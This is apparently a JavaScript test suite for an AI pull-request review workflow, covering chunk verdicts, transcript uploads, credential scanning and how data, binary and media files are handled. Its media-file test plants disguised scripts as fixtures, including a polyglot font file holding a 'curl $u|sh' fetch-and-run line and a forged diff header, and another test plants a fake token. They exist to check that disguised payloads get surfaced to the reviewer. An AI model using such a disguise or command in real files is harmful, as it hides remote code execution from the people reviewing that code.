  assert.deepEqual(JSON.parse(short.review).coverage, { read: 3, changed: 4 });
  // A chunk with more than its share of comments is incomplete.
  const many = await extractChunks([chunk(13), chunk(0)]);
  assert.match(
    many.verdict,
    /^chunk 1 of 2: the review returned no comment list$/u,
  );
});

test("a chunk that failed, did not run or returned no verdict keeps the review incomplete", async () => {
  const good = { findings: 0, files_read: 2, summary: "S", comments: [] };
  for (const [reviews, env, sizes, reason] of [
    [
      [good, good],
      { CHUNK_OUTCOMES: "success,failure,skipped,skipped" },
      undefined,
      /^chunk 2 of 2: the review step did not succeed$/u,
    ],
    [
      [good, good, good],
      { CHUNK_OUTCOMES: "success,success,skipped,skipped" },
      undefined,
      /^chunk 3 of 3: the review step did not succeed$/u,
    ],
    [
      [good, null],
      {},
      undefined,
      /^chunk 2 of 2: the leg wrote no structured output$/u,
    ],
    [
      [good, { ...good, files_read: undefined }],
      {},
      undefined,
      /^chunk 2 of 2: the review returned no files_read count$/u,
    ],
    [[good, good], {}, [10, null], /^chunk 2 of 2: its diff file is missing/u],
    [
      [good, good],
      {},
      [10, 300001],
      /^chunk 2 of 2: its diff file is missing, not a regular file, or over the read budget$/u,
    ],
  ]) {
    const outputs = await extractChunks(reviews, env, sizes);
    assert.match(outputs.verdict, reason);
    assert.equal(outputs.review, undefined);
  }
  // A chunk count that does not match its file counts is one review of an
  // over-budget diff: partial.
  const one = await extractChunks([good, good], { CHUNK_FILES: "2" });
  assert.equal(one.verdict, "complete");
  assert.equal(JSON.parse(one.review).coverage.over_budget, 700000);
});

test("every model leg uploads its sealed transcript under a job id unique in the run", () => {
  const artifact = /^lane-transcript-(.+)-([1-9][0-9]{0,4})$/u;
  const jobId = /^[A-Za-z_][A-Za-z0-9_-]{0,99}$/u;
  const seen = new Set();
  for (const [name, job] of Object.entries({
    "review-key": key,
    "review-subscription": subscription,
    "review-fallback": fallback,
  })) {
    const outcome = job.steps.findIndex((s) => s.id === "review-outcome");
    assert.ok(outcome >= 0, `${name} has the outcome step`);
    const uploads = job.steps
      .map((s, index) => ({ s, index }))
      .filter(({ s }) => s.uses === "$/.github/actions/upload-lane-transcript");
    // The first chunk's launcher keeps its execution file; the chunk loop
    // keeps one transcript of every later chunk.
    const legs = job.steps
      .filter((s) =>
        /^\$\/\.github\/actions\/(run-claude-cli|run-review-chunks)$/u.test(
          s.uses ?? "",
        ),
      )
      .map((s) => ({
        id: s.id,
        file:
          s.uses === "$/.github/actions/run-review-chunks"
            ? "transcript-file"
            : "execution-file",
      }));
    assert.equal(uploads.length, legs.length, name);
    assert.equal(legs.length, 2, name);
    legs.forEach((leg, i) => {
      const { s, index } = uploads[i];
      assert.ok(index > outcome, `${name}: ${s.name} follows the outcome step`);
      assert.equal(s["continue-on-error"], true);
      assert.equal(
        s.if,
        `always() && steps.${leg.id}.outputs.${leg.file} != ''`,
      );
      assert.equal(
        s.with["execution-file"],
        `\${{ steps.${leg.id}.outputs.${leg.file} }}`,
      );
      assert.equal(
        s.with["public-key"],
        `\${{ inputs.lane-transcript-public-key }}`,
      );
      for (const lane of ["code", "security"]) {
        const id = s.with["job-id"]
          .replace(`\${{ inputs.lane }}`, lane)
          .replace(`\${{ github.job }}`, name);
        assert.match(id, jobId);
        assert.equal(seen.has(id), false, id);
        seen.add(id);
        assert.equal(artifact.exec(`lane-transcript-${id}-1`)?.[1], id);
      }
    });
  }
  assert.equal(seen.size, 12);
  assert.equal(
    workflow.on.workflow_call.inputs["lane-transcript-public-key"].default,
    "",
  );
});

const SCAN_ACTION = "$/.github/actions/scan-upload";
const isUpload = (s) =>
  String(s.uses ?? "").startsWith("actions/upload-artifact@");

test("every upload follows a credential scan over the same path, and a scan that is not clean withholds it", () => {
  const uploads = [];
  for (const [name, job] of Object.entries({
    "check-key-credit": workflow.jobs["check-key-credit"],
    "review-key": key,
    "review-subscription": subscription,
    "review-fallback": fallback,
    "publish-review": status,
  })) {
    job.steps.forEach((upload, index) => {
      if (!isUpload(upload)) return;
      uploads.push(name);
      const scan = job.steps
        .slice(0, index)
        .reverse()
        .find((s) => s.uses === SCAN_ACTION);
      assert.ok(scan, `${name}: ${upload.name} has a scan step before it`);
      assert.equal(
        scan.with.path,
        upload.with.path,
        `${name}: the scan reads the path the upload sends`,
      );
      assert.equal(
        scan.if,
        upload.if.replace(` && steps.${scan.id}.outputs.clean == 'true'`, ""),
        `${name}: the scan runs whenever the upload would`,
      );
      const steps = {
        "handoff-file": { outputs: { sha256: "a".repeat(64) } },
        "credit-marker": { outcome: "success" },
        "probe-marker": { outcome: "success" },
        held: { outcome: "skipped" },
        [scan.id]: { outputs: { clean: "true" } },
      };
      // The comment record uploads in comments mode, the shadow report in
      // any other.
      const inputs = {
        publish: upload.if.includes("inputs.publish == 'comments'")
          ? "comments"
          : "shadow",
      };
      assert.equal(
        evaluate(upload.if, { steps, inputs }),
        true,
        `${name}: a clean scan uploads`,
      );
      for (const clean of ["", null]) {
        steps[scan.id].outputs.clean = clean;
        assert.equal(
          evaluate(upload.if, { steps, inputs }),
          false,
          `${name}: a hit or a failed scan withholds the upload`,
        );
      }
    });
  }
  // The gate's probing marker, the key job's credit-stop marker, each leg's
  // review handoff, then the lane comment record and the shadow report.
  assert.deepEqual(uploads, [
    "check-key-credit",
    "review-key",
    "review-key",
    "review-subscription",
    "review-fallback",
    "publish-review",
    "publish-review",
  ]);
});

test("scan-upload withholds a planted credential without printing it, and passes a clean file", async () => {
  const { main, checkImports } = require("../actions/scan-upload/scan.cjs");
  const directory = makeTemporaryDirectory("scan-upload-");
  // A stand-in gate with the scanLeak return shape; claude-code-plugins tests the rule set itself.
  const gate = path.join(directory, "gate.mjs");
  fs.writeFileSync(
    gate,
    'export const scanLeak = (bytes) => (Buffer.from(bytes).includes("FAKE".repeat(9)) ? { block: "GitHub token", credential: true } : {});\n',
  );
  // Built at run time: a GitHub token prefix and 36 letters spelling FAKE, never a live token.
  const planted = ["gh", "p_", "FAKE".repeat(9)].join("");
  const handoff = path.join(directory, "review-key.json");
  const output = path.join(directory, "github-output");
  const run = async (gatePath) => {
    fs.writeFileSync(output, "");
    const write = process.stdout.write;
    let printed = "";
    process.stdout.write = (chunk) => {
      printed += chunk;
      return true;
    };
    try {
      const code = await main(
        { SCAN_PATHS: handoff, GITHUB_OUTPUT: output },
        gatePath,
      );
      return { code, printed, outputs: fs.readFileSync(output, "utf8") };
    } finally {
      process.stdout.write = write;
    }
  };
  fs.writeFileSync(
    handoff,
    JSON.stringify({ review: `a review naming ${planted}` }),
  );
  let result = await run(gate);
  assert.equal(result.code, 1);
  assert.equal(result.outputs, "", "no clean output");
  assert.match(
    result.printed,
    /::error::scan-upload: GitHub token; nothing is uploaded\. Rotate this credential/u,
  );
  assert.ok(!result.printed.includes(planted), "the value is never printed");
  fs.writeFileSync(handoff, JSON.stringify({ review: "a clean review" }));
  result = await run(gate);
  assert.equal(result.code, 0);
  assert.equal(result.outputs, "clean=true\n");
  // A gate that cannot load withholds the upload too.
  result = await run(path.join(directory, "absent.mjs"));
  assert.equal(result.code, 1);
  assert.equal(result.outputs, "");
  assert.throws(
    () => checkImports('import x from "./other.mjs";'),
    /node builtins/u,
  );
  checkImports('import { readFileSync } from "node:fs";');
});

test("scan-upload fetches the gate with /usr/bin/git, no system or global config and a minimal env", () => {
  const source = fs.readFileSync(
    path.join(__dirname, "..", "actions", "scan-upload", "scan.cjs"),
    "utf8",
  );
  assert.match(
    source,
    /execFileSync\("\/usr\/bin\/git", \["-c", "core\.hooksPath=\/dev\/null", \.\.\.args\]/u,
  );
  assert.match(source, /GIT_CONFIG_NOSYSTEM: "1"/u);
  assert.match(source, /GIT_CONFIG_GLOBAL: "\/dev\/null"/u);
  assert.match(source, /PATH: "\/usr\/bin:\/bin"/u);
  assert.doesNotMatch(
    source,
    /\.\.\.process\.env/u,
    "no inherited environment",
  );
});

// Generated data files (claude-code-plugins#12558's 184 KB verdict records).
// One git fixture drives the full-diff step and the incremental scope step, so
// their rules agree. The base's list declares data/*.json and four globs that
// each meet one exception; the head declares more in a list only it holds.
function dataFixture() {
  const { dir, origin } = originRepo("pr-review-cli-data-");
  const write = (file, text) => writeAt(origin, file, text);
  // 400 records of about 30 bytes: a change to every record, or the file
  // added whole, is a diff section well over DATA_FLOOR_BYTES (7500); one
  // record deleted is a section of a few hundred bytes.
  const records = (tag, skip = -1) =>
    Array.from({ length: 400 }, (_, i) =>
      i === skip ? "" : `{"id":${i},"verdict":"${tag}"}\n`,
    ).join("");
  write(
    "scripts/data-files.txt",
    "# generated verdict records\n\ndata/*.json\nbin/*.json\n.github/*.json\nheld/*.json\nlink.json\n",
  );
  for (const [file, text] of [
    [".github/data.json", "g1\n"],
    ["bin/tool.json", "t1\n"],
    ["data/other.json", records("same1")],
    ["data/small.json", records("FAIL")],
    ["data/verdicts.json", records("same1")],
    ["docs/a.txt", "doc1\n"],
    ["docs/b.txt", "doc1\n"],
    ["held/data.json", "h1\n"],
    ["src/a.js", "a1\n"],
  ])
    write(file, text);
  git(origin, "add", "-A");
  git(origin, "commit", "--quiet", "-m", "base");
  const base = git(origin, "rev-parse", "HEAD");
  for (const [file, text] of [
    [".github/data.json", "g2\n"],
    ["bin/tool.json", "t2\n"],
    ["data/other.json", records("same2")],
    ["data/small.json", records("FAIL", 200)],
    ["data/verdicts.json", records("same2")],
    ["data/new.json", records("new")],
    ["data/odd name.json", "o\n"],
    ["docs/a.txt", "doc2\n"],
    ["docs/b.txt", "doc2\n"],
    ["head-only/x.json", "x\n"],
    ["held/data.json", "h2\n"],
    ["scripts/head-data.txt", "src/*.js\nhead-only/*.json\n"],
    ["src/a.js", "a2\n"],
  ])
    write(file, text);
  fs.symlinkSync("src/a.js", path.join(origin, "link.json"));
  git(origin, "add", "-A");
  git(origin, "update-index", "--chmod=+x", "bin/tool.json");
  git(origin, "commit", "--quiet", "-m", "head");
  const head = git(origin, "rev-parse", "HEAD");
  const clone = () => {
    const work = path.join(dir, `work-${fs.readdirSync(dir).length}`);
    git(dir, "clone", "--quiet", origin, work);
    return work;
  };
  return { dir, base, head, clone };
}

// Every changed path, sorted as git lists them; data/new.json, data/other.json
// and data/verdicts.json are the base list's data files. Each other path is
// kept: bin/tool.json turned executable, .github/data.json matches
// SENSITIVE_PATHS, held/data.json matches hold-paths, link.json is a symlink,
// "data/odd name.json" is outside the plain-path characters, data/small.json's
// one deleted record is under DATA_FLOOR_BYTES, and the rest are declared by
// no list the base holds.
const DATA_CHANGED = [
  ".github/data.json",
  "bin/tool.json",
  "data/new.json",
  "data/odd name.json",
  "data/other.json",
  "data/small.json",
  "data/verdicts.json",
  "docs/a.txt",
  "docs/b.txt",
  "head-only/x.json",
  "held/data.json",
  "link.json",
  "scripts/head-data.txt",
  "src/a.js",
];
const DATA_DECLARED = [
  "data/new.json",
  "data/other.json",
  "data/verdicts.json",
];

test("the full-diff step leaves the data files the base branch declares out of the diff, list, total and copy groups, in every leg", () => {
  const fixture = dataFixture();
  const job = key;
  const fullDiff = step(job, "full-diff");
  const run = (generatedData) => {
    const work = fixture.clone();
    const output = `${work}.out`;
    const result = spawnSync("bash", bashArgs(fullDiff), {
      cwd: work,
      encoding: "utf8",
      env: {
        PATH: process.env.PATH,
        HOME: fixture.dir,
        GH_TOKEN: "test-token",
        GITHUB_SERVER_URL: "https://github.invalid",
        GITHUB_OUTPUT: output,
        MERGE_BASE: fixture.base,
        HEAD_SHA: fixture.head,
        DIFF_FILE: fullDiff.env.DIFF_FILE,
        FILE_LIST: fullDiff.env.FILE_LIST,
        HOLD_PATHS: "held/**\n",
        SENSITIVE_PATHS: workflow.env.SENSITIVE_PATHS,
        GENERATED_COPIES: "",
        GENERATED_DATA: generatedData,
        DATA_FLOOR_BYTES: workflow.env.DATA_FLOOR_BYTES,
      },
    });
    assert.equal(result.status, 0, result.stderr);
    const read = (file) =>
      fs.existsSync(path.join(work, file))
        ? fs.readFileSync(path.join(work, file), "utf8")
        : undefined;
    return {
      stdout: result.stdout,
      out: fs.readFileSync(output, "utf8"),
      list: read(".claude-lane/files.txt"),
      data: read(".claude-lane/data-files.txt"),
      diff: read(".claude-lane/pr.diff"),
      identical: read(".claude-lane/identical.txt"),
    };
  };
  const declared = run("scripts/data-files.txt");
  const kept = DATA_CHANGED.filter((p) => !DATA_DECLARED.includes(p));
  assert.equal(declared.list, `${kept.join("\n")}\n`, job.name);
  assert.match(declared.out, /^files=11$/mu, job.name);
  assert.match(declared.out, /^data=3$/mu, job.name);
  assert.equal(declared.data, `${DATA_DECLARED.join("\n")}\n`, job.name);
  for (const p of DATA_DECLARED)
    assert.doesNotMatch(
      declared.diff,
      new RegExp(`^diff --git a/${p} `, "mu"),
      p,
    );
  assert.match(declared.diff, /^diff --git a\/src\/a\.js b\/src\/a\.js$/mu);
  // The size is the diff's own, with the data files' sections gone.
  assert.match(
    declared.out,
    new RegExp(`^bytes=${Buffer.byteLength(declared.diff)}$`, "mu"),
  );
  // data/other.json and data/verdicts.json change identically, but they left
  // the scope, so only the docs pair groups.
  assert.match(declared.out, /^copies=1$/mu, job.name);
  assert.equal(declared.identical, "docs/a.txt\tdocs/b.txt\n", job.name);
  assert.match(
    declared.out,
    /3 generated data file\(s\) the base branch declares are in neither the diff nor the list/u,
  );
  // No list, a list the base lacks, or one only the head holds: nothing is
  // declared, every changed file is in scope, and both pairs group.
  for (const generatedData of [
    "",
    "scripts/missing.txt",
    "scripts/head-data.txt",
  ]) {
    const none = run(generatedData);
    assert.equal(none.list, `${DATA_CHANGED.join("\n")}\n`, generatedData);
    assert.match(none.out, /^files=14$/mu, generatedData);
    assert.match(none.out, /^data=0$/mu, generatedData);
    assert.equal(none.data, undefined, generatedData);
    assert.match(none.out, /^copies=2$/mu, generatedData);
    assert.doesNotMatch(none.out, /generated data file/u, generatedData);
    assert.equal(
      /::warning::The merge base holds no generated-data file at /u.test(
        none.stdout,
      ),
      generatedData !== "",
      generatedData,
    );
  }
});

test("an incremental review leaves the data files the base branch declares out of its list, count and diff, in every leg", async () => {
  const fixture = dataFixture();
  const LAST = "b".repeat(40);
  // A declared data file's change since the last review is about 12 KB, over
  // DATA_FLOOR_BYTES (7500); every other file's, data/small.json's included,
  // is one line. A file in `omitted` has the patch the API drops when large.
  const BIG = `@@ -1,2000 +1,2000 @@\n${"-x\n+y\n".repeat(2000)}`.trimEnd();
  const scope = async (job, generatedData, changed, omitted = []) => {
    const work = fixture.clone();
    const dir = path.join(`${work}.lane`);
    fs.mkdirSync(dir);
    const compares = {
      [`main...${fixture.head}`]: { merge_base_commit: { sha: fixture.base } },
      [`main...${LAST}`]: { merge_base_commit: { sha: fixture.base } },
      [`${LAST}...${fixture.head}`]: {
        status: "ahead",
        files: changed.map((filename) => ({
          filename,
          status: "modified",
          ...(omitted.includes(filename)
            ? {}
            : {
                patch: DATA_DECLARED.includes(filename)
                  ? BIG
                  : "@@ -1 +1 @@\n-x\n+y",
              }),
          changes: 2,
        })),
      },
    };
    const marker = {
      id: 41,
      user: { login: "github-actions[bot]" },
      body: `<!-- claude-lane-reviewed-head lane=claude-review sha=${LAST} -->\n<!-- claude-lane-reviewed-base ref=main merge-base=none caller=.github/workflows/review.yml -->\n**claude-review** reviewed it.`,
    };
    const github = {
      hook: { after: () => {}, error: () => {}, wrap: () => {} },
      paginate: async (fn) => fn(),
      graphql: async (_query, { cursor }) =>
        pullRequestPage(
          {
            head: fixture.head,
            changedFiles: DATA_CHANGED.length,
            comments: [marker],
          },
          cursor,
        ),
      rest: {
        pulls: {
          listFiles: () =>
            DATA_CHANGED.map((filename) => ({ filename, status: "modified" })),
        },
        repos: {
          compareCommitsWithBasehead: async ({ basehead }) => {
            assert.ok(basehead in compares, basehead);
            return { data: compares[basehead] };
          },
        },
      },
    };
    const outputs = {};
    const warnings = [];
    const values = {
      GITHUB_WORKFLOW_REF: "o/r/.github/workflows/review.yml@refs/pull/7/merge",
      LANE: "claude-review",
      INCREMENTAL: "true",
      DOCS_ONLY_PATHS: "",
      EVENT_ACTION: "synchronize",
      PR_NUMBER: "7",
      HEAD_SHA: fixture.head,
      BASE_REF: "main",
      DIFF_FILE: path.join(dir, "incremental.diff"),
      FILE_LIST: path.join(dir, "incremental-files.txt"),
      DATA_LIST: path.join(dir, "incremental-data-files.txt"),
      HOLD_PATHS: "held/**\n",
      SENSITIVE_PATHS: workflow.env.SENSITIVE_PATHS,
      GENERATED_DATA: generatedData,
      DATA_FLOOR_BYTES: workflow.env.DATA_FLOOR_BYTES,
      GIT_TOKEN: "test-token",
      GITHUB_SERVER_URL: "https://github.invalid",
      RUNNER_TEMP: dir,
    };
    await runActionStep(
      step(job, "scope"),
      values,
      {
        require,
        github,
        context: { repo: { owner: "o", repo: "r" } },
        core: {
          setSecret: () => {},
          setOutput: (k, v) => {
            outputs[k] = v;
          },
          info: () => {},
          warning: (message) => warnings.push(message),
        },
      },
      work,
    );
    const read = (file) =>
      fs.existsSync(file) ? fs.readFileSync(file, "utf8") : undefined;
    return {
      outputs,
      warnings,
      list: read(values.FILE_LIST),
      data: read(values.DATA_LIST),
      diff: read(values.DIFF_FILE),
    };
  };
  const job = key;
  // The push changed every file: the three data files alone leave the
  // scope, and each exception stays, as in the full-diff step.
  const kept = DATA_CHANGED.filter((p) => !DATA_DECLARED.includes(p));
  const mixed = await scope(job, "scripts/data-files.txt", DATA_CHANGED);
  assert.equal(mixed.outputs.scope, "incremental", job.name);
  assert.equal(mixed.outputs.files, "11", job.name);
  assert.equal(mixed.list, `${kept.join("\n")}\n`, job.name);
  assert.equal(mixed.outputs.data, "3", job.name);
  assert.equal(mixed.data, `${DATA_DECLARED.join("\n")}\n`, job.name);
  for (const p of DATA_DECLARED) assert.ok(!mixed.diff.includes(p), p);
  // Each section is "diff --git a/<p> b/<p>\nstatus: modified\n@@ -1 +1 @@\n-x\n+y\n",
  // 2 * length + 52 bytes (60 for a.js, as above), joined by one newline.
  assert.equal(
    mixed.outputs.bytes,
    String(
      kept.reduce((sum, p) => sum + 2 * p.length + 52, 0) + kept.length - 1,
    ),
    job.name,
  );
  assert.deepEqual(mixed.warnings, [], job.name);
  assert.match(
    mixed.outputs.note,
    /^The push also changed 3 generated data file\(s\) the base branch declares, in neither the diff nor the list; do not review them\.$/mu,
  );
  // A push of data files alone needs no review, and says why.
  const dataOnly = await scope(job, "scripts/data-files.txt", [
    "data/verdicts.json",
  ]);
  assert.equal(dataOnly.outputs.review, "false", job.name);
  assert.equal(dataOnly.outputs.skip, "no-change", job.name);
  assert.equal(
    dataOnly.outputs["skip-reason"],
    `every file changed since the review of ${LAST} is a generated data file the base branch declares`,
  );
  // A data file whose large patch the API dropped leaves the scope before
  // the missing-patch check, so the push stays incremental; a dropped
  // patch on any other file still needs a whole review.
  const unshown = await scope(
    job,
    "scripts/data-files.txt",
    ["data/verdicts.json", "src/a.js"],
    ["data/verdicts.json"],
  );
  assert.equal(unshown.outputs.scope, "incremental", job.name);
  assert.equal(unshown.outputs.files, "1", job.name);
  assert.equal(unshown.list, "src/a.js\n", job.name);
  assert.equal(unshown.data, "data/verdicts.json\n", job.name);
  const unshownCode = await scope(
    job,
    "scripts/data-files.txt",
    ["data/verdicts.json", "src/a.js"],
    ["src/a.js"],
  );
  assert.equal(unshownCode.outputs.scope, "whole", job.name);
  // A list only the head holds declares nothing, with a warning.
  const headOnly = await scope(job, "scripts/head-data.txt", [
    "head-only/x.json",
    "src/a.js",
  ]);
  assert.equal(headOnly.outputs.files, "2", job.name);
  assert.equal(headOnly.list, "head-only/x.json\nsrc/a.js\n", job.name);
  assert.equal(headOnly.outputs.data, "0", job.name);
  assert.equal(headOnly.data, undefined, job.name);
  assert.match(
    headOnly.warnings[0],
    /^The merge base holds no generated-data file at scripts\/head-data\.txt;/u,
  );
});

test("the extract step names the data files the job left out, and a count its list cannot back is incomplete", async () => {
  const dir = makeTemporaryDirectory("pr-review-cli-extract-data-");
  const list = (name, text) => {
    fs.writeFileSync(path.join(dir, name), text);
    return path.join(dir, name);
  };
  const review = JSON.stringify({
    findings: 0,
    files_read: 2,
    summary: "S",
    comments: [],
  });
  const named = await extract(
    { structured: review },
    {
      WHOLE_FILES: "2",
      DATA: "2",
      DATA_LIST: list("ok.txt", "data/a.json\ndata/b.json\n"),
    },
  );
  assert.equal(named.verdict, "complete");
  assert.deepEqual(JSON.parse(named.review).coverage, {
    read: 2,
    changed: 2,
    data_files: ["data/a.json", "data/b.json"],
  });
  for (const [what, DATA_LIST] of [
    ["one name short", list("short.txt", "data/a.json\n")],
    [
      "a name outside the plain characters",
      list("odd.txt", "data/a.json\ndata/`b`.json\n"),
    ],
    ["no list", path.join(dir, "missing.txt")],
  ]) {
    const unnamed = await extract(
      { structured: review },
      { WHOLE_FILES: "2", DATA: "2", DATA_LIST },
    );
    assert.equal(
      unnamed.verdict,
      "the job could not name the generated data files it left out",
      what,
    );
    assert.equal(unnamed.review, undefined, what);
  }
  // No data files: the coverage carries no list.
  const none = await extract(
    { structured: review },
    { WHOLE_FILES: "2", DATA: "0", DATA_LIST: list("stale.txt", "x.json\n") },
  );
  assert.deepEqual(JSON.parse(none.review).coverage, { read: 2, changed: 2 });
});

// Binary files (claude-code-plugins#13097's fixtures.tar.gz archives): the
// full-diff step names the files in scope numstat counts no lines for, and
// the extract step records them in the coverage without changing a count.
test("the full-diff step names the binary files in scope, in every leg", () => {
  const { dir, origin } = originRepo("pr-review-cli-binary-");
  const write = (file, data) => writeAt(origin, file, data);
  const gz = (n) => Buffer.from([0x1f, 0x8b, 0x08, 0x00, n, 0x00, 0xff]);
  write("a/fixtures.tar.gz", gz(1));
  write("gone.bin", gz(9));
  write("src/a.js", "a1\n");
  git(origin, "add", "-A");
  git(origin, "commit", "--quiet", "-m", "base");
  const base = git(origin, "rev-parse", "HEAD");
  write("a/fixtures.tar.gz", gz(2));
  write("b/fixtures.tar.gz", gz(3));
  write("odd name.bin", gz(4));
  write("src/a.js", "a2\n");
  fs.rmSync(path.join(origin, "gone.bin"));
  git(origin, "add", "-A");
  git(origin, "commit", "--quiet", "-m", "head");
  const head = git(origin, "rev-parse", "HEAD");
  const job = key;
  const fullDiff = step(job, "full-diff");
  const work = path.join(dir, `work-${fs.readdirSync(dir).length}`);
  git(dir, "clone", "--quiet", origin, work);
  const output = `${work}.out`;
  const result = spawnSync("bash", bashArgs(fullDiff), {
    cwd: work,
    encoding: "utf8",
    env: {
      PATH: process.env.PATH,
      HOME: dir,
      GH_TOKEN: "test-token",
      GITHUB_SERVER_URL: "https://github.invalid",
      GITHUB_OUTPUT: output,
      MERGE_BASE: base,
      HEAD_SHA: head,
      DIFF_FILE: fullDiff.env.DIFF_FILE,
      FILE_LIST: fullDiff.env.FILE_LIST,
      HOLD_PATHS: "",
      SENSITIVE_PATHS: workflow.env.SENSITIVE_PATHS,
      GENERATED_COPIES: "",
      GENERATED_DATA: "",
      DATA_FLOOR_BYTES: workflow.env.DATA_FLOOR_BYTES,
    },
  });
  assert.equal(result.status, 0, result.stderr);
  const out = fs.readFileSync(output, "utf8");
  // Every file stays in scope; the deleted one is on no list, and the
  // binary with a space in its name is counted in scope but not named.
  assert.match(out, /^files=4$/mu, job.name);
  assert.match(out, /^binary=2$/mu, job.name);
  assert.equal(
    fs.readFileSync(path.join(work, ".claude-lane/binary-files.txt"), "utf8"),
    "a/fixtures.tar.gz\nb/fixtures.tar.gz\n",
    job.name,
  );
  assert.equal(
    step(job, "extract").env.BINARY,
    `\${{ steps.full-diff.outputs.binary }}`,
  );
  assert.equal(
    step(job, "extract").env.BINARY_LIST,
    ".claude-lane/binary-files.txt",
  );
});

test("the full-diff step shows a media file whose extension and magic bytes agree by its header only, in every leg", () => {
  const { dir, origin } = originRepo("pr-review-cli-media-");
  // A 400 KB recording, over READ_BUDGET under --text, with NUL bytes.
  // Bytes distinct per seed, so git pairs no two fixtures as a rename;
  // none is printable, so no file has printable runs.
  const noise = (seed, length) =>
    Buffer.from(
      Array.from(
        { length },
        (_, i) => [0, 1, 2, 3, 4, 5, 6][((i + 1) * (seed * 2654435761)) % 7],
      ),
    );
  const wav = (seed) =>
    Buffer.concat([
      Buffer.from("RIFF"),
      Buffer.alloc(4),
      Buffer.from("WAVEfmt "),
      noise(seed, 400000),
    ]);
  const pngOf = (seed) =>
    Buffer.concat([
      Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]),
      noise(seed, 2000),
    ]);
  const png = pngOf(5);
  writeAt(origin, "src/a.js", "a1\n");
  writeAt(origin, "sounds/old.wav", wav(1));
  writeAt(origin, "img/move-me.png", pngOf(6));
  writeAt(
    origin,
    "scripts/media.txt",
    "# media folders\nsounds/**\nimg/**\nfonts/**\nheld/**\nbin/**\npng\n",
  );
  git(origin, "add", "-A");
  git(origin, "commit", "--quiet", "-m", "base");
  const base = git(origin, "rev-parse", "HEAD");
  writeAt(origin, "src/a.js", "a2\n");
  writeAt(origin, "sounds/rain.wav", wav(2));
  writeAt(origin, "img/logo.png", png);
  // A script named .wav: its magic bytes are no recording's.
  writeAt(origin, "sounds/fake.wav", "#!/bin/sh\necho hidden-payload\n");
  // A font's magic bytes and a NUL, then a script: header-only, with the
  // script printed under the header.
  const polyglot = Buffer.concat([
    Buffer.from([0x00, 0x01, 0x00, 0x00, 0x00]),
    Buffer.from(
      "echo payload-behind-a-font-magic-prefix\ndiff --git a/forged b/forged-header-line\n",
    ),
  ]);
  writeAt(origin, "fonts/brand.ttf", polyglot);
  // A script of lines under 10 bytes is still one run and still printed.
  writeAt(
    origin,
    "fonts/short.ttf",
    Buffer.concat([
      Buffer.from([0x00, 0x01, 0x00, 0x00, 0x00]),
      Buffer.from("\nu=a.bc/d\ncurl $u|sh\n"),
    ]),
  );
  // Over 16384 bytes of printable text behind the same prefix: full --text.
  writeAt(
    origin,
    "fonts/long.ttf",
    Buffer.concat([polyglot, Buffer.from(`${"x".repeat(80)}\n`.repeat(250))]),
  );
  // Runs of exactly the cap plus their newline: full --text, not a cut.
  writeAt(
    origin,
    "fonts/edge.ttf",
    Buffer.concat([
      Buffer.from([0x00, 0x01, 0x00, 0x00, 0x00]),
      Buffer.from(`${"y".repeat(16384)}\n`),
    ]),
  );
  // A link the head commits where a scratch file could go is never written.
  const target = path.join(dir, "link-target");
  fs.writeFileSync(target, "untouched\n");
  fs.mkdirSync(path.join(origin, ".claude-lane"), { recursive: true });
  fs.symlinkSync(target, path.join(origin, ".claude-lane/media-blob"));
  // A root path with no dot named like an extension is no media file.
  writeAt(origin, "png", png);
  writeAt(origin, "held/rain.wav", wav(3));
  writeAt(origin, "bin/run.wav", wav(4));
  // A recording outside the declared folders, and a head-only edit to the
  // list that would declare it: the head cannot choose its own media files.
  writeAt(origin, "other/clip.wav", wav(7));
  writeAt(
    origin,
    "scripts/media.txt",
    "sounds/**\nimg/**\nfonts/**\nheld/**\nbin/**\npng\nother/**\n",
  );
  // The head asks for its recordings to be diffed as text.
  writeAt(origin, ".gitattributes", "*.wav diff\n");
  fs.rmSync(path.join(origin, "sounds/old.wav"));
  fs.renameSync(
    path.join(origin, "img/move-me.png"),
    path.join(origin, "img/moved.png"),
  );
  git(origin, "add", "-A");
  git(origin, "update-index", "--chmod=+x", "bin/run.wav");
  git(origin, "commit", "--quiet", "-m", "head");
  const head = git(origin, "rev-parse", "HEAD");
  for (const job of [key, subscription, fallback]) {
    const fullDiff = step(job, "full-diff");
    const work = path.join(dir, `work-${fs.readdirSync(dir).length}`);
    git(dir, "clone", "--quiet", origin, work);
    const output = `${work}.out`;
    const result = spawnSync("bash", bashArgs(fullDiff), {
      cwd: work,
      encoding: "utf8",
      env: {
        PATH: process.env.PATH,
        HOME: dir,
        GH_TOKEN: "test-token",
        GITHUB_SERVER_URL: "https://github.invalid",
        GITHUB_OUTPUT: output,
        MERGE_BASE: base,
        HEAD_SHA: head,
        DIFF_FILE: fullDiff.env.DIFF_FILE,
        FILE_LIST: fullDiff.env.FILE_LIST,
        HOLD_PATHS: "held/**\n",
        SENSITIVE_PATHS: workflow.env.SENSITIVE_PATHS,
        GENERATED_COPIES: "",
        GENERATED_DATA: "",
        MEDIA_PATHS: "scripts/media.txt",
        DATA_FLOOR_BYTES: workflow.env.DATA_FLOOR_BYTES,
      },
    });
    assert.equal(result.status, 0, result.stderr);
    const out = fs.readFileSync(output, "utf8");
    const diff = fs.readFileSync(
      path.join(work, ".claude-lane/pr.diff"),
      "latin1",
    );
    const section = (p) => {
      const start = diff.indexOf(`diff --git a/${p} b/${p}\n`);
      assert.notEqual(
        start,
        -1,
        `${job.name}: no section for ${p} in ${diff
          .split("\n")
          .filter(
            (l) =>
              l.startsWith("diff --git") ||
              l.startsWith("rename") ||
              l.startsWith("similarity"),
          )
          .join(" | ")}`,
      );
      const next = diff.indexOf("\ndiff --git ", start + 1);
      return diff.slice(start, next === -1 ? diff.length : next + 1);
    };
    // The recordings and the image are header-only, the deletion included,
    // whatever the head's .gitattributes asks.
    for (const p of ["img/logo.png", "sounds/old.wav", "sounds/rain.wav"]) {
      assert.match(
        section(p),
        /^Binary files .* differ$/mu,
        `${job.name}: ${p}`,
      );
      assert.ok(
        section(p).length < 400,
        `${job.name}: ${p} is ${section(p).length} bytes`,
      );
    }
    // A moved image is the one rename section the split step expects.
    const moved = diff.indexOf(
      "diff --git a/img/move-me.png b/img/moved.png\n",
    );
    assert.notEqual(moved, -1, job.name);
    assert.ok(diff.indexOf("\ndiff --git ", moved + 1) - moved < 400, job.name);
    // A script named .wav, a held path and an executable stay in the --text diff.
    assert.match(
      section("sounds/fake.wav"),
      /^\+echo hidden-payload$/mu,
      job.name,
    );
    assert.ok(section("held/rain.wav").length > 400000, job.name);
